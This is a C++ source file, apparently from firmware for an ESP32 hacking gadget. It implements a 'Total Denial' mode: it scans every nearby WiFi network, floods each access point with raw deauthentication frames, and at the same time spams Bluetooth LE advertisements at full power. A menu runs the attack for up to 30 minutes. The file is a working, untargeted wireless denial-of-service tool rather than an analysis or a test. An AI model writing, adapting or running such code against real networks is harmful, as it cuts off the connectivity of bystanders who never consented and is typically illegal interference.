#include "bbh_jam.h"

#include <NimBLEDevice.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <vector>

#include "core/display.h"
#include "globals.h"
#include "modules/bbh/bbh_journal.h"
#include "modules/ble/BLE_Suite.h"
#include "modules/wifi/wifi_atks.h"

// Owned by wifi_atks.cpp (not header-declared).
extern bool wifi_atk_setWifi();
extern bool wifi_atk_unsetWifi();

/************************
**  Total Denial: one loop, two radios
 **  - WiFi slice: deauth burst rounds across all scanned APs
 **  - BLE slice: advertising start/stop cycle (its 150ms gaps = uplink window)
 **  - JAM feed: state + remaining, once per second
 ************************/
void bbhJam::totalDenial(uint32_t durationMs, bool bleJam) {
    if (durationMs == 0) durationMs = 60000;
    const uint32_t t0 = millis();

    // ---- BLE side: non-interactive adv spam (same recipe as DoS advertisingSpam)
    NimBLEAdvertising *pAdv = nullptr;
    if (bleJam) {
        BLEStateManager::deinitBLE(true);
        delay(300);
        const String spamName = String("BBH-JAM-") + String(random(256), HEX);
        NimBLEDevice::init(spamName.c_str()); // NimBLE wants std::string; String -> c_str
        NimBLEDevice::setPower(ESP_PWR_LVL_P9);
        pAdv = NimBLEDevice::getAdvertising();
        if (pAdv) {
            uint8_t spamData[10] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
                                    0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
            pAdv->setManufacturerData(spamData, sizeof(spamData));
            pAdv->setName(spamName.c_str());
            pAdv->addServiceUUID(NimBLEUUID("12345678-1234-5678-1234-567812345678"));
        } else {
            bleJam = false; // no adv available -> wifi-only jam
            Serial.println("[JAM] adv unavailable, wifi-only");
        }
    }

    // ---- WiFi side: one scan, then deauth-burst rounds
    wifi_atk_setWifi();
    std::vector<wifi_ap_record_t> recs;
    const int n = WiFi.scanNetworks(false, false);
    for (int i = 0; i < n; i++) {
        wifi_ap_record_t rec;
        memset(&rec, 0, sizeof(rec));
        memcpy(rec.bssid, WiFi.BSSID(i), 6);
        rec.primary = (uint8_t)WiFi.channel(i);
        const String ssid = WiFi.SSID(i);
        if (ssid.length()) strncpy((char *)rec.ssid, ssid.c_str(), sizeof(rec.ssid) - 1);
        recs.push_back(rec);
    }
    WiFi.scanDelete();
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));

    const char *state = bleJam ? "combo" : "wifi";
    Serial.printf("JAM state=%s remaining=%lu\n", state, (unsigned long)durationMs);
    bbhJournal::log("jam.start", String(durationMs) + "ms ble=" + String(bleJam ? 1 : 0));
    uint32_t lastFeed = 0;
    unsigned long cycles = 0;

    while ((uint32_t)(millis() - t0) < durationMs) {
        if (check(EscPress)) break;
        for (const auto &rec : recs) {
            wsl_bypasser_send_raw_frame(&rec, rec.primary, rec.bssid);
            for (int f = 0; f < 50; f++) {
                send_raw_frame(deauth_frame, sizeof(deauth_frame_default));
                if (check(EscPress)) break;
            }
        }
        if (recs.empty()) delay(50); // no APs -> keep the rhythm
        // BLE spam cycle: start(0)/stop + delays = natural arbiter gap
        if (bleJam && pAdv) {
            pAdv->start(0);
            delay(100);
            pAdv->stop();
            delay(50);
        } else {
            delay(150);
        }
        cycles++;
        const uint32_t elapsed = millis() - t0;
        if (elapsed - lastFeed >= 1000) {
            lastFeed = elapsed;
            Serial.printf("JAM state=%s remaining=%lu\n", state,
                          (unsigned long)(durationMs - elapsed));
        }
    }

    if (bleJam && pAdv) pAdv->stop();
    if (bleJam) BLEStateManager::deinitBLE(true);
    wifi_atk_unsetWifi();
    Serial.printf("JAM state=idle remaining=0 cycles=%lu\n", cycles);
    bbhJournal::log("jam.end", "cycles=" + String(cycles));
    returnToMenu = true;
}

/*****************
**  Duration picker menu (Jam Suite entry)
 *****************/
void bbhJam::totalDenialMenu(void) {
    while (true) {
        std::vector<Option> localOptions = {
            {"30 seconds",  []() { totalDenial(30000); }   },
            {"1 minute",   []() { totalDenial(60000); }    },
            {"5 minutes",  []() { totalDenial(300000); }   },
            {"10 minutes", []() { totalDenial(600000); }   },
            {"30 minutes", []() { totalDenial(1800000); } },
            {"Back",       []() {}                         },
        };
        int selected = loopOptions(localOptions, MENU_TYPE_SUBMENU, "Total Denial");
        if (selected == -1 || selected == (int)localOptions.size() - 1) return;
    }
}
